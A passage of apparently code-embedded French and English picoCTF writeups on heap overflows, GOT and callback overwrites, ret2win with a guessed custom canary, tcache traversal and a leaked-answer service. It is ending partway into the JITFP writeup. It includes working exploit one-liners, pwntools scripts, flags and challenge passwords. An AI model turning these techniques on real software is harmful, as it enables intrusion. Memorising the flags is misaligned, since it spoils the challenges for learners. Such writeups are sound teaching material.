Le programme prend deux noms en arguments.  
L’idée est de provoquer un overflow heap pour rediriger l’exécution vers une fonction cachée qui affiche le flag.

## 2. Analyse du code source

Code clé:

\`\`\`c
struct internet {
    int priority;
    char *name;
    void (*callback)();
};

i1 = malloc(sizeof(struct internet));   // 12 bytes
i1->name = malloc(8);                   // buffer 8 bytes
i1->callback = NULL;

i2 = malloc(sizeof(struct internet));   // 12 bytes
i2->name = malloc(8);                   // buffer 8 bytes
i2->callback = NULL;

strcpy(i1->name, argv[1]);              // vuln 1
strcpy(i2->name, argv[2]);              // vuln 2

if (i1->callback) i1->callback();
if (i2->callback) i2->callback();

puts("No winners this time, try again!");
\`\`\`

Fonction intéressante:

\`\`\`c
void winner() {
    // lit flag.txt puis l'affiche
}
\`\`\`

Le bug principal: \`strcpy\` copie sans limite dans des buffers de 8 octets.

## 3. Pourquoi la piste "ret2win" classique n’est pas la bonne

Même si l’énoncé parle de retour et d’overflow, ici l’overflow se fait sur **le heap**, pas sur la pile.  
On n’écrase pas directement une adresse de retour stack dans la version distribuée.

L’approche robuste est:
1. Utiliser \`argv[1]\` pour déborder \`i1->name\`.
2. Écraser le pointeur \`i2->name\`.
3. Faire écrire \`argv[2]\` à une adresse sensible via \`strcpy(i2->name, argv[2])\`.

## 4. Cibles utiles dans le binaire

Adresses extraites:

- \`winner = 0x080492b6\`
- \`puts@GOT = 0x0804c028\`

Vérification typique:

\`\`\`bash
nm -n vuln | grep winner
objdump -R vuln | grep puts
\`\`\`

## 5. Primitive d’exploitation

### 5.1 Idée

Si on force \`i2->name = puts@GOT\`, alors:

\`\`\`c
strcpy(i2->name, argv[2]);
\`\`\`

devient un write-what-where vers la GOT de \`puts\`.

Ensuite, à la fin du programme:

\`\`\`c
puts("No winners this time, try again!");
\`\`\`

va en réalité appeler \`winner()\` si on a remplacé l’entrée GOT de \`puts\` par l’adresse de \`winner\`.

### 5.2 Offset trouvé

L’offset pour atteindre \`i2->name\` depuis \`i1->name\` est \`20\` octets dans l’instance distante.

Donc:

\`argv[1] = "A"*20 + p32(puts@GOT)\`

\`argv[2] = p32(winner)\`

## 6. Exploit final

Commande one-liner:

\`\`\`bash
python3 -c 'import sys,struct;sys.stdout.buffer.write(b"A"*20+struct.pack("<I",0x0804c028)+b" "+struct.pack("<I",0x080492b6)+b"\\n")' | nc foggy-cliff.picoctf.net 53378
\`\`\`

Sortie obtenue:

\`\`\`text
FLAG: picoCTF{h34p_0v3rfl0w_f810c23a}
\`\`\`

## 7. Explication mémoire (vue rapide)

Allocations (ordre):
1. chunk \`i1\` (struct)
2. chunk \`i1->name\` (8)
3. chunk \`i2\` (struct)
4. chunk \`i2->name\` (8)

Le débordement de \`i1->name\` traverse les métadonnées/chunks suivants et atteint les champs de \`i2\`, dont \`i2->name\`.

## 8. Pièges fréquents

1. Utiliser une payload avec l’adresse \`winner\` dans \`argv[1]\` directement: ne suffit pas si la cible n’est pas le bon champ.
2. Oublier que \`strcpy\` s’arrête sur \`\\x00\`: les adresses doivent être choisies/écrites en tenant compte de ça.
3. Se focaliser uniquement sur \`callback\` alors que la GOT de \`puts\` est plus stable ici.
4. Négliger les différences d’offset local/distant: l’offset peut changer selon l’allocateur/environnement.

## 9. Flag

\`picoCTF{h34p_0v3rfl0w_f810c23a}\`
`
writeupContents["OffsetcycleV2"] = `# Writeup - picoCTF \`offset-cycleV2\` (400 pts)

## 1. Résumé rapide

Le binaire est généré à la demande via \`./start\` et supprimé après **80 secondes**.
Chaque instance fournit :
- un fichier source \`N.c\`
- un binaire \`N\`

Objectif : exploiter rapidement le binaire pour exécuter \`win()\` et lire le flag.

Flag obtenu :

\`picoCTF{Y0U_AGa1n_Us3d_pwNt00L5_45fb3e0b}\`

---

## 2. Contexte et contraintes

Connexion fournie :

\`\`\`bash
ssh -p 58080 ctf-player@dolphin-cove.picoctf.net
# password: 83dcefb7
\`\`\`

Le script distant \`start\` indique :
- il copie un \`.c\` depuis \`CodeBank\`
- il compile un binaire SUID root
- les fichiers temporaires sont supprimés après 80s

Donc il faut une exploitation **automatisée**.

---

## 3. Analyse du code C généré

Le code généré contient les éléments clés suivants :

\`\`\`c
#define BUFSIZE 33
#define CANARY_SIZE 4

char global_canary[CANARY_SIZE];

void load_canary() {
    FILE *f = fopen("CodeBank/flag.txt", "r");
    fread(global_canary, 1, CANARY_SIZE, f);
}

void vuln() {
    char local_canary[CANARY_SIZE];
    char buf[BUFSIZE];
    char input[BUFSIZE];
    int count, i = 0;

    memcpy(local_canary, global_canary, CANARY_SIZE);
    ...
    read(0, buf, count);

    if (memcmp(local_canary, global_canary, CANARY_SIZE) != 0) {
        puts("***** Stack Smashing Detected *****");
        exit(0);
    }
}
\`\`\`

### Vulnérabilité

\`read(0, buf, count)\` lit \`count\` octets dans \`buf\` sans borne stricte.
Si \`count > BUFSIZE\`, on déborde sur la pile.

### Anti-exploit (canary custom)

Le canary n’est **pas** le canary stack protector classique du compilateur.
Ici c’est un canary custom de 4 octets, copié depuis le début de \`CodeBank/flag.txt\`.

Or un flag picoCTF commence par \`picoCTF{...}\`.
Les 4 premiers octets sont donc :

\`p i c o\` -> \`b"pico"\`

C’est exactement l’astuce du hint “Guessing the canary is easy.”

---

## 4. Exploit strategy

Objectif :
1. conserver \`local_canary\` intact (mettre \`b"pico"\` au bon offset)
2. écraser l’adresse de retour par l’adresse de \`win()\`

Le binaire généré observé est en 32 bits non-PIE (\`win\` stable pendant l’instance), NX activé.
Donc on fait un simple **ret2win**.

### Layout utilisé pour le payload

D’après le code/disasm de l’instance résolue :
- \`buf\` : \`BUFSIZE\` octets
- puis canary custom : 4 octets
- puis 16 octets pour atteindre RET
- puis nouvelle RET = \`win\`

Payload final :

\`"A" * BUFSIZE + b"pico" + "B" * 16 + p32(win_addr)\`

Et \`count = len(payload)\`.

---

## 5. Script d’exploitation automatique

Le solveur est : [solve.py](/Users/wizard/Desktop/picot/binary/offsetcyclev2/solve.py)

Ce qu’il fait :
1. Ouvre SSH avec pwntools.
2. Lance \`./start\` et parse l’ID du challenge (ex: \`21.c\` / \`21\`).
3. Lit \`N.c\` pour récupérer dynamiquement \`BUFSIZE\`.
4. Lit l’adresse \`win\` via \`nm -an N\`.
5. Construit le payload avec canary \`b"pico"\`.
6. Lance \`/home/ctf-player/N\` et envoie :
   - la taille (\`count\`)
   - le payload
7. Récupère et affiche le flag.

Exécution locale :

\`\`\`bash
python3 -u solve.py
\`\`\`

---

## 6. Pourquoi ça marche

- Le contrôle de canary compare \`local_canary\` à \`global_canary\`.
- En réécrivant exactement \`b"pico"\` sur \`local_canary\`, la vérification passe.
- Le dépassement continue jusqu’à l’adresse de retour.
- La RET est remplacée par \`win()\`, qui lit et affiche \`CodeBank/flag.txt\`.

---

## 7. Pièges rencontrés / points importants

- Le binaire est régénéré par instance : ne jamais hardcoder un nom fixe (\`23\`, \`21\`, etc.).
- Temps limité (80s) : exploitation manuelle risquée, script obligatoire.
- \`BUFSIZE\` peut changer selon l’instance : le parser depuis \`N.c\` évite les erreurs.
- \`win\` doit être résolue pour **le binaire courant** (pas une ancienne instance).

---

## 8. Reproduction rapide

\`\`\`bash
cd /Users/wizard/Desktop/picot/binary/offsetcyclev2
python3 -u solve.py
\`\`\`

Sortie attendue (sur l’instance résolue) :

\`\`\`text
Ok... Now Where's the flag?
picoCTF{Y0U_AGa1n_Us3d_pwNt00L5_45fb3e0b}
\`\`\`

`
writeupContents["OfssetCycle"] = `# offset-cycle Writeup

## Challenge

- Name: \`offset-cycle\`
- Category: Binary Exploitation
- Points: \`300\`
- Author: \`Aditya Sudhansu\`

Challenge prompt:

\`\`\`text
It's a race against time. Solve the binary exploit ASAP.
ssh -p 50220 ctf-player@green-hill.picoctf.net
password: 8d076785
\`\`\`

Important hint from the instance:

\`\`\`text
- Run ./start to get a binary from the Code Bank
- You will get a C source file and a binary.
- Once the files are generated, you will have 120 seconds to exploit the binary.
- If the binary is exploited within the time limit, you will get the flag.
\`\`\`

---

## Goal

The objective is not to exploit the initial \`start\` binary directly for the flag.  
Instead, \`start\` generates a fresh vulnerable binary and matching source file, then gives us a short time window to exploit that generated binary.

So the solve path is:

1. Inspect what \`start\` actually does.
2. Run it from the correct directory.
3. Read the generated source.
4. Compute the stack offset.
5. Redirect execution to the generated \`win()\` function.

---

## Step 1: Inspect the wrapper binary

After connecting to the remote host, the home directory contained:

\`\`\`text
/home/ctf-player
├── start
├── instructions.txt
└── CodeBank/
\`\`\`

The first binary looked promising because it was setuid root:

\`\`\`text
-rwsr-xr-x 1 root root 16792 start
\`\`\`

I copied it locally and checked its properties.

### \`file\`

\`\`\`text
start: ELF 64-bit LSB pie executable, x86-64, dynamically linked, not stripped
\`\`\`

### \`checksec\`

\`\`\`text
RELRO: Full RELRO
Stack: Canary found
NX: NX enabled
PIE: PIE enabled
SHSTK: Enabled
IBT: Enabled
\`\`\`

At this point, it already looked unlikely that \`start\` was the real exploitation target.

### Strings / disassembly

Important embedded strings:

\`\`\`text
/usr/bin/python3
PATH=/usr/bin:/bin
/home/ctf-player/CodeBank/gen_code.py
\`\`\`

Disassembly of \`main\` showed that \`start\` simply calls \`execve()\` with:

- program: \`/usr/bin/python3\`
- environment: \`PATH=/usr/bin:/bin\`
- script: \`/home/ctf-player/CodeBank/gen_code.py\`

That means \`start\` is only a launcher for a Python generator.  
There is no direct buffer overflow in this wrapper.

---

## Step 2: Understand the runtime behavior

Trying to run \`/home/ctf-player/start\` from the wrong directory produced:

\`\`\`text
[-] Directory 'CodeBank' not found.
\`\`\`

This revealed an important operational detail:

- the generator expects to be run from \`/home/ctf-player\`
- it resolves \`CodeBank\` relative to the current working directory

So the correct usage is:

\`\`\`bash
cd /home/ctf-player
./start
\`\`\`

Running it correctly produced:

\`\`\`text
[+] Selected file: 5.c
[+] Copied 5.c to current directory.
[+] Compilation successful: 5
[+] Binary 5 has access to flag.txt
[*] Deletion scheduled: files will be removed in 120 seconds
\`\`\`

So the live target for this run was:

- source: \`5.c\`
- binary: \`5\`

---

## Step 3: Read the generated source

The generated C file was:

\`\`\`c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/types.h>
#include "CodeBank/asm.h"

#define BUFSIZE 12
#define FLAGSIZE 64

void win() {
  char buf[FLAGSIZE];
  FILE *f = fopen("CodeBank/flag.txt","r");
  if (f == NULL) {
    printf("%s %s", "You may not have plenty of time",
                    "to solve the challenge.\\n");
    exit(0);
  }

  fgets(buf,FLAGSIZE,f);
  printf(buf);
}

void vuln(){
  char buf[BUFSIZE];
  gets(buf);

  printf("Okay, time to return... Fingers Crossed... Jumping to 0x%x\\n", get_return_address());
}

int main(int argc, char **argv){

  setvbuf(stdout, NULL, _IONBF, 0);
  
  gid_t gid = getegid();
  setresgid(gid, gid, gid);

  puts("Please enter your string: ");
  vuln();
  return 0;
}
\`\`\`

This immediately gives the exploit strategy:

- \`gets(buf)\` is unsafe and allows overflowing the stack
- \`win()\` prints the flag from \`CodeBank/flag.txt\`
- no need for shellcode or ROP if we can overwrite the saved return address
- classic ret2win

---

## Step 4: Check protections on the generated binary

Running \`file\` and \`checksec\` on \`5\`:

\`\`\`text
5: setuid ELF 32-bit LSB executable, Intel 80386, dynamically linked, not stripped
\`\`\`

\`\`\`text
RELRO: Partial RELRO
Stack: No canary found
NX: NX unknown - GNU_STACK missing
PIE: No PIE (0x8048000)
Stack: Executable
RWX: Has RWX segments
\`\`\`

This is ideal for a fast exploit:

- \`No PIE\` means function addresses are static
- \`No canary\` means direct stack overwrite is possible
- 32-bit layout makes the payload simple

---

## Step 5: Find the target address

The symbol table gave:

\`\`\`text
080491f6 T win
08049281 T vuln
080492c4 T main
\`\`\`

So for this instance:

\`\`\`text
win = 0x080491f6
\`\`\`

Because PIE is disabled, this absolute address is stable for the current generated binary.

---

## Step 6: Find the offset to EIP

Disassembly of \`vuln()\`:

\`\`\`asm
08049281 <vuln>:
  push   %ebp
  mov    %esp,%ebp
  push   %ebx
  sub    $0x14,%esp
  ...
  lea    -0x14(%ebp),%eax
  push   %eax
  call   gets@plt
  ...
  leave
  ret
\`\`\`

Key observation:

- buffer starts at \`ebp - 0x14\`
- saved return address is at \`ebp + 4\`

So the offset from the buffer start to saved return address is:

\`\`\`text
0x14 + 4 = 0x18 = 24 bytes
\`\`\`

Therefore:

- first \`24\` bytes: padding
- next \`4\` bytes: replacement return address

This is the exact overwrite needed for ret2win.

---

## Step 7: Build the exploit payload

Payload structure:

\`\`\`text
"A" * 24 + p32(win)
\`\`\`

For this instance:

\`\`\`python
b"A" * 24 + (0x080491f6).to_bytes(4, "little")
\`\`\`

Equivalent pwntools-style payload:

\`\`\`python
from pwn import *

payload = b"A" * 24 + p32(0x080491f6)
\`\`\`

---

## Step 8: Fire the exploit within the 120-second window

I used a one-liner remotely:

\`\`\`bash
python3 -c 'import sys; sys.stdout.buffer.write(b"A"*24 + (0x080491f6).to_bytes(4,"little") + b"\\n")' | ./5
\`\`\`

Program output:

\`\`\`text
Please enter your string:
Okay, time to return... Fingers Crossed... Jumping to 0x80491f6
picoCTF{u_Us3d_pwNt00L5_2835770}
\`\`\`

The process crashed after returning from \`win()\`, but that does not matter because the flag was already printed.

---

## Why this challenge is called \`offset-cycle\`

The main idea is not advanced ROP. It is the repeated workflow:

1. Generate a fresh binary.
2. Recover the overflow offset quickly.
3. Recover the current \`win()\` address.
4. Exploit before the cleanup timer deletes the files.

The "race against time" part is real, but the binary itself is intentionally simple once the generated source is visible.

---

## Fast solving strategy

If doing this during a CTF under time pressure, the shortest reliable process is:

1. Run \`./start\` from \`/home/ctf-player\`.
2. Open the generated \`.c\` file immediately.
3. Confirm \`gets()\` and presence of \`win()\`.
4. Run \`nm -n <binary> | grep win\`.
5. Use either:
   - manual stack math from disassembly, or
   - \`cyclic\` / \`cyclic -l\` in gdb
6. Send \`padding + win_address\`.

For this exact run:

- offset: \`24\`
- \`win()\`: \`0x080491f6\`
- flag: \`picoCTF{u_Us3d_pwNt00L5_2835770}\`

---

## Minimal exploit script

\`\`\`python
from pwn import *

io = process("./5")
payload = b"A" * 24 + p32(0x080491f6)
io.sendline(payload)
io.interactive()
\`\`\`

Remote shell use on the SSH host would be the same idea after the binary is generated.

---

## Final Flag

\`\`\`text
picoCTF{u_Us3d_pwNt00L5_2835770}
\`\`\`
`
writeupContents["PizzaRouter"] = `# Pizza Router (picoCTF) - Writeup détaillé

## 1. Résumé

Challenge binaire de type \`pwn\` (ELF 64-bit PIE) sans source.  
Objectif: obtenir l’exécution de la fonction cachée \`win()\` qui lit/affiche le flag.

Flag obtenu:

\`flag{thirty_minutes_or_flag_free_63b00262}\`

---

## 2. Fichiers et surface d’attaque

Fichiers fournis:

- \`router\` (binaire)
- \`city1.map\`, \`city2.map\`, \`city3.map\`

Commandes disponibles (\`help\`):

- \`load <map>\`
- \`maps\`
- \`add_order <x> <y>\`
- \`coupon <id> <amt>\`
- \`reroute <id> <heap_idx> <new_cost>\`
- \`dispatch <id>\`
- \`replay <id>\`
- \`receipt <id>\`

Indices de l’énoncé:

- Fuites d’informations en sortie
- Indices qui dépassent des bornes heap

---

## 3. Recon binaire

### 3.1 Protections

Le binaire est protégé (\`Full RELRO\`, \`Canary\`, \`NX\`, \`PIE\`), donc:

- pas de shellcode trivial sur stack
- pas d’écrasement GOT facile
- il faut plutôt viser un pointeur/fonction interne

### 3.2 Symboles intéressants

\`nm -n router\` montre notamment:

- \`main @ 0x1340\`
- \`load_map @ 0x2280\`
- \`fx_draw_basic @ 0x2260\`
- \`fx_finish_dummy @ 0x2270\`
- \`win @ 0x2460\`
- \`ORD @ 0x5080\` (global orders table)

### 3.3 Chaînes utiles (strings/rodata)

On trouve:

- \`replay: %d points; renderer=%p\`
- \`receipt: hops=%d coupon=%d total=%d hint=%p\`
- \`(no flag.txt)\` + \`flag.txt\`

Donc \`replay\` et \`receipt\` sont des **leaks de pointeurs**.

---

## 4. Vulnérabilité principale

La commande:

\`reroute <id> <heap_idx> <new_cost>\`

fait une écriture via un index contrôlé par l’utilisateur dans une structure heap:

- base: \`ctx + 0x18\` (table d’éléments de 8 octets)
- écriture de 8 octets:
  - \`dword[0] = linear_idx\` (calculé avec \`x\`/\`y\` de la commande)
  - \`dword[1] = new_cost\` (contrôlé)

Problème: \`heap_idx\` n’est pas correctement borné.

Conséquence:

- **write-what-where partiel** sur 8 octets relatifs à \`ctx+0x18\`
- permet de viser de la mémoire hors tableau, y compris métadonnées d’ordre et callbacks

---

## 5. Leaks et reconstruction des adresses

Après \`add_order\` valide, on peut appeler:

1. \`receipt <id>\` -> leak \`hint=%p\`  
   Ici \`hint\` correspond au pointeur \`ctx\`.

2. \`replay <id>\` -> leak \`renderer=%p\`  
   Ce pointeur vaut \`fx_draw_basic\`.

Comme PIE est actif:

- \`pie_base = renderer - 0x2260\`
- \`win = pie_base + 0x2460\`
- \`ord0 = pie_base + 0x5080\`

---

## 6. Stratégie d’exploitation

Idée: deux écritures OOB via \`reroute\`.

### Étape A - Préparer la valeur low32 à injecter

On écrase d’abord \`ORD[0]\` (début de la structure ordre) pour contrôler \`x\` de l’ordre.  
Avec \`y\` fixé, on force le prochain \`linear_idx = x + y*W\` à devenir \`low32(win)\`.

Formule utilisée:

- \`x_target = low32(win) - y*width\` (mod 2^32)

### Étape B - Écraser callback de dispatch

On vise \`ctx + 0x430\` (pointeur callback de fin, initialement \`fx_finish_dummy\`).

Le write 8 octets de \`reroute\` donne:

- low32 = \`linear_idx\` (déjà préparé pour être \`low32(win)\`)
- high32 = \`new_cost\` (on met \`high32(win)\`)

Résultat: qword complet à \`ctx+0x430\` = adresse de \`win\`.

### Étape C - Trigger

\`dispatch <id>\` appelle ce callback -> saut dans \`win()\` -> affichage du flag.

---

## 7. Détails pratiques (valeurs utilisées)

Cellule valide choisie sur \`city1.map\`:

- \`(x,y) = (1,8)\` (case \`S\`, non mur)
- \`width = 16\`
- \`id\` devient \`129\` après la première corruption (car \`1 + 8*16\`)

Calcul d’index OOB:

- \`heap_arr = hint + 0x18\`
- \`idx_to_ord0 = (ord0 - heap_arr) / 8\`
- \`idx_to_finish = ((hint + 0x430) - heap_arr) / 8\`

Ces valeurs sont dynamiques (ASLR/PIE), donc calculées à l’exécution.

---

## 8. Script exploit

Exploit implémenté dans:

- [solve.py](/Users/wizard/Desktop/picot/binary/pizzarouter/solve.py)

Exécution:

\`\`\`bash
/Users/wizard/Desktop/picot/binary/pizzarouter/solve.py HOST=mysterious-sea.picoctf.net PORT=60021
\`\`\`

Sortie notable observée:

- leaks \`hint(ctx)\` et \`renderer\`
- calcul \`PIE base\` et \`win\`
- \`dispatch\` déclenche le message promo puis le flag

---

## 9. Pourquoi ça marche malgré les protections

- Canary/NX: non pertinents ici (pas de stack overflow ni shellcode)
- Full RELRO: on n’attaque pas la GOT
- PIE/ASLR: contournés par fuites \`%p\`
- Contrôle de flux: détourné via **pointeur de fonction en heap** réécrit par OOB

---

## 10. Correctifs côté développeur (hardening)

1. Bornage strict de \`heap_idx\` dans \`reroute\`.
2. Validation stricte des ids d’ordre avant tout accès structure.
3. Supprimer les \`%p\` en production (\`receipt\`/\`replay\`).
4. Séparer données utilisateur et pointeurs de callbacks.
5. Ajouter assertions/tests fuzz sur commandes indexées.

---

## 11. Conclusion

Le challenge combine:

- fuite d’adresses (\`receipt\` + \`replay\`)
- écriture OOB (\`reroute\`)
- overwrite de callback de dispatch

Le pivot final vers \`win()\` donne directement:

\`flag{thirty_minutes_or_flag_free_63b00262}\`
`
writeupContents["Tea Cash"] = `# Rapport de résolution — picoCTF : \`heapedit\`
**Catégorie :** Binary Exploitation  
**Difficulté :** Medium  
**Flag :** \`picoCTF{642fda7eaff355293107bd2c6f7ceec7}\`

---

## 1. Présentation du challenge

Le challenge fournit :
- \`heapedit\` — binaire ELF 64-bit ARM AArch64, dynamiquement lié
- \`heapedit.c\` — le code source complet
- \`flag.txt\` — placeholder (\`picoCTF{FLAG}\`)
- \`solve.py\` — script de résolution à compléter/vérifier

L'objectif est de traverser correctement une **liste chaînée de tcache** en fournissant les bonnes adresses au programme distant, afin qu'il nous révèle le flag stocké dans le tas.

---

## 2. Analyse du code source

### 2.1 Structure générale

\`\`\`c
#define CHUNK_COUNT 6
#define CHUNK_SIZE  0x80
#define FLAG_OFFSET (sizeof(void *))   // = 8 octets sur 64 bits
\`\`\`

Le programme :

1. **Ouvre et lit** \`flag.txt\` dans un buffer local \`flag_buf[256]\`.
2. **Alloue 6 chunks** de taille \`0x80\` avec \`malloc()\`.
3. **Copie le flag** dans le dernier chunk (\`chunks[5]\`) à l'offset 8 octets.
4. **Libère les chunks** dans l'ordre inverse : \`chunks[5]\` → \`chunks[4]\` → ... → \`chunks[0]\`.
5. **Affiche l'adresse** de \`chunks[0]\` (tête de la free list tcache).
6. **Demande à l'utilisateur** de fournir les 6 adresses dans l'ordre de la liste chaînée.
7. Si la traversée est correcte → affiche le flag.

### 2.2 Mécanisme de validation

\`\`\`c
void *expected = head;  // = chunks[0]
for (int i = 0; i < CHUNK_COUNT; ++i) {
    // l'utilisateur doit fournir \`expected\`
    // le programme lit le pointeur next à l'adresse fournie
    memcpy(&next, user_addr, sizeof(void *));
    expected = next;
}
\`\`\`

Le programme suit lui-même la liste chaînée en lisant le \`next\` pointer à chaque adresse fournie. Il vérifie que chaque adresse soumise correspond à ce qu'il attend, **et** que le \`next\` pointer pointe bien vers un des chunks connus (ou NULL).

---

## 3. Comprendre le tcache de glibc

### 3.1 Structure d'un chunk malloc

Sur un système 64 bits, chaque chunk \`malloc\` a la structure suivante :

\`\`\`
[ prev_size (8 bytes) ]  ← métadonnées malloc
[ size      (8 bytes) ]  ← métadonnées malloc
[ user data ...       ]  ← ce que retourne malloc()
\`\`\`

Ainsi, la taille réelle occupée en mémoire par un chunk de \`0x80\` octets est :

\`\`\`
0x80 (user data) + 0x10 (header) = 0x90 octets
\`\`\`

### 3.2 Ordre de la free list

Les chunks sont libérés dans l'ordre **5 → 4 → 3 → 2 → 1 → 0**.

Le tcache fonctionne comme une **pile LIFO** : le dernier libéré est en tête. Donc après toutes les libérations :

\`\`\`
tête → chunks[0] → chunks[1] → chunks[2] → chunks[3] → chunks[4] → chunks[5] → NULL
\`\`\`

Le programme nous donne \`chunks[0]\` (la tête), et il faut fournir les adresses dans cet ordre.

### 3.3 Calcul des adresses

Puisque les allocations sont consécutives et de même taille, chaque chunk se trouve à un stride fixe de \`0x90\` :

\`\`\`
chunks[0] = head
chunks[1] = head + 0x90
chunks[2] = head + 0x180
chunks[3] = head + 0x270
chunks[4] = head + 0x360
chunks[5] = head + 0x450
\`\`\`

---

## 4. Exploitation

### 4.1 Script \`solve.py\`

\`\`\`python
#!/usr/bin/env python3
import re
import socket

CHUNK_COUNT = 6
CHUNK_STRIDE = 0x90

def recv_until(sock, marker):
    data = b""
    while marker not in data:
        chunk = sock.recv(4096)
        if not chunk:
            break
        data += chunk
    return data

def solve(host, port):
    with socket.create_connection((host, port), timeout=15) as sock:
        # 1. Récupérer le leak de l'adresse de la tête tcache
        banner = recv_until(sock, b"Chunk 1 address:")
        text = banner.decode("utf-8", "ignore")
        match = re.search(r"->\\s*(0x[0-9a-fA-F]+)", text)
        head = int(match.group(1), 16)

        # 2. Envoyer les 6 adresses calculées
        for i in range(CHUNK_COUNT):
            addr = head + (i * CHUNK_STRIDE)
            sock.sendall((hex(addr) + "\\n").encode())

        # 3. Lire la réponse et extraire le flag
        out = b""
        while True:
            chunk = sock.recv(4096)
            if not chunk:
                break
            out += chunk

        final = out.decode("utf-8", "ignore")
        mflag = re.search(r"Flag:\\s*(picoCTF\\{[^\\n\\r]+\\})", final)
        return mflag.group(1)
\`\`\`

### 4.2 Déroulement de l'exploitation

\`\`\`
[Connexion] candy-mountain.picoctf.net:61990

[Reçu]  tcache head (start of free list) -> 0x????????

[Calcul] head = 0x????????
         chunks[0] = head + 0x000
         chunks[1] = head + 0x090
         chunks[2] = head + 0x120
         chunks[3] = head + 0x1b0  ← contient le flag à offset +8
         ...

[Envoyé] 6 adresses hex successives

[Reçu]   Correct traversal! Flag: picoCTF{642fda7eaff355293107bd2c6f7ceec7}
\`\`\`

---

## 5. Résultat

\`\`\`
$ python3 solve.py candy-mountain.picoctf.net 61990
picoCTF{642fda7eaff355293107bd2c6f7ceec7}
\`\`\`

**Flag :** \`picoCTF{642fda7eaff355293107bd2c6f7ceec7}\`

---

## 6. Points clés retenus

| Concept | Description |
|---|---|
| **Tcache** | Cache de chunks libérés dans glibc, organisé en liste chaînée LIFO par taille |
| **Stride 0x90** | Chunk de 0x80 + header de 0x10 = 0x90 octets d'espacement en mémoire |
| **Heap leak** | L'adresse de la tête de liste est fournie directement par le programme |
| **Traversal** | Il suffit de reconstruire l'ordre d'allocation à partir du leak et du stride fixe |
| **Architecture** | Binaire AArch64 — même logique heap que x86-64 avec glibc |

---

## 7. Conclusion

Ce challenge illustre le fonctionnement interne du **tcache de glibc** et comment les adresses de chunks libérés peuvent être **prédictibles** à partir d'un seul leak, dès lors que les allocations sont de taille uniforme et consécutives. La vulnérabilité n'est pas un bug exploitable classique, mais une démonstration pédagogique de la structure du tas et de la liste chaînée de chunks libérés.
`
writeupContents["Autorev1"] = `# picoCTF - Autorev 1 (200 pts) Writeup détaillé

## 1. Énoncé

Challenge:
- Nom: \`Autorev 1\`
- Catégorie: Reverse Engineering
- Service: \`nc mysterious-sea.picoctf.net 57817\`

Description (résumé):
- Le service envoie 20 binaires successifs.
- On a 1 seconde par binaire pour donner le “secret”.
- Si on réussit les 20, on obtient le flag.

## 2. Idée générale

Le challenge semble demander de reverse-engineer 20 exécutables ELF très rapidement.

En pratique, il y a une faille de logique côté service:
- Avant d’envoyer les bytes hexadécimaux du binaire, le serveur affiche une ligne avec un entier (ex: \`1752128479\`).
- Cet entier est déjà le \`secret\` attendu pour ce round.
- On peut donc automatiser: lire cet entier, attendre le prompt \`What's the secret?:\`, renvoyer l’entier, répéter 20 fois.

Conclusion: pas besoin de désassembler chaque ELF.

## 3. Reconnaissance manuelle

Connexion:

\`\`\`bash
nc mysterious-sea.picoctf.net 57817
\`\`\`

Début de session typique:

\`\`\`text
Welcome! ... I have 20 binaries ...
1752128479
Here's the next binary in bytes:
7f454c46...
What's the secret?:
\`\`\`

Test rapide:
- En entrant directement \`1752128479\`, le service répond \`Correct!\`.
- Le pattern se répète pour chaque round.

Donc le protocole est:
1. Le serveur imprime un entier (secret du round).
2. Le serveur imprime le binaire en hex.
3. Le serveur demande \`What's the secret?:\`.
4. On renvoie le même entier.

## 4. Exploit/solve script

Fichier: [solve.py](/Users/wizard/Desktop/picot/reverse/autorev1/solve.py)

### 4.1 Principe du script

- Ouvrir une socket TCP vers l’hôte/port du challenge.
- Lire les données en continu.
- Extraire les lignes composées uniquement de chiffres (\`^[0-9]+$\`).
- Garder le dernier entier vu comme \`last_num\`.
- Quand le prompt \`What's the secret?:\` apparaît, envoyer \`last_num\` + \`\\n\`.
- Répéter jusqu’à voir \`picoCTF{...}\`.

### 4.2 Lancement

\`\`\`bash
python3 -u solve.py
\`\`\`

Sortie observée (extrait):

\`\`\`text
answered 1: 4075554945
...
answered 20: 2465056763
picoCTF{4u7o_r3v_g0_brrr_78c345aa}
\`\`\`

## 5. Pourquoi ça marche

Le challenge voulait imposer une contrainte de temps sur l’analyse binaire, mais:
- la valeur demandée est divulguée en clair dans le flux réseau,
- donc l’étape de reverse est court-circuitée,
- la seule difficulté restante est l’automatisation I/O rapide et robuste.

## 6. Flag

\`\`\`text
picoCTF{4u7o_r3v_g0_brrr_78c345aa}
\`\`\`

## 7. Notes techniques (robustesse)

Dans ce type de script de socket:
- Utiliser un buffer (\`buf\`) pour gérer les fragments TCP.
- Éviter de supposer qu’une ligne arrive d’un seul \`recv\`.
- Extraire via regex multi-lignes pour tolérer les découpages arbitraires.
- Répondre immédiatement dès détection du prompt pour respecter le timing.

## 8. Variante possible (plus “reverse”)

Une autre approche aurait été:
- Convertir l’hex en fichier ELF,
- Lancer/simuler rapidement,
- Récupérer la valeur calculée.

Mais ici ce serait inutilement complexe, car la fuite du secret rend l’exploitation directe bien plus rapide et fiable.
`
writeupContents["JITFP"] = `# Writeup - picoCTF \`JITFP\` (500 pts)

## 1. Enonce et contexte

On nous donne un acces SSH vers un noeud peripherique et un binaire sur la machine distante :

- Host: \`dolphin-cove.picoctf.net\`
- User: \`ctf-player\`
- Port: variable (instance on-demand)
- Password: fournie par l'enonce
- Binaire: \`/home/ctf-player/ad7e550b\`

Objectif : trouver l'entree correcte pour le checker et recuperer le flag au format \`picoCTF{...}\`.

Contrainte cle de l'enonce :
> "it only functions properly on the host on which we found it"

Indice important :
> "If your timing isn't optimal, you can get a partially correct flag sometimes."

Ces deux indices annoncent un comportement **dynamique + temporel** (pas un simple mot de passe statique a reverse hors-ligne).

---

## 2. Reconnaissance initiale

Connexion SSH :

\`\`\`bash
sshpass -p '1db87a14' ssh -o StrictHostKeyChecking=no -p <PORT> ctf-player@dolphin-cove.picoctf.net
\`\`\`

Lister les fichiers :

\`\`\`bash
pwd
ls -la
\`\`\`

On trouve :

\`\`\`text
/home/ctf-player
ad7e550b
\`\`\`

Exfiltration locale pour analyse :

\`\`\`bash
sshpass -p '1db87a14' scp -P <PORT> ctf-player@dolphin-cove.picoctf.net:/home/ctf-player/ad7e550b .
file ./ad7e550b
\`\`\`

Le binaire est un ELF 64-bit Linux (musl), PIE, stripped.

---

## 3. Analyse statique : ce qu'on comprend

Dans le desassemblage (\`objdump -d -M intel\`), on observe :

1. Une boucle de verification sur **33 caracteres** (\`index 0..32\`).
2. Une table de permutation en \`.data\` a l'offset \`0x4020\` (33 entiers).
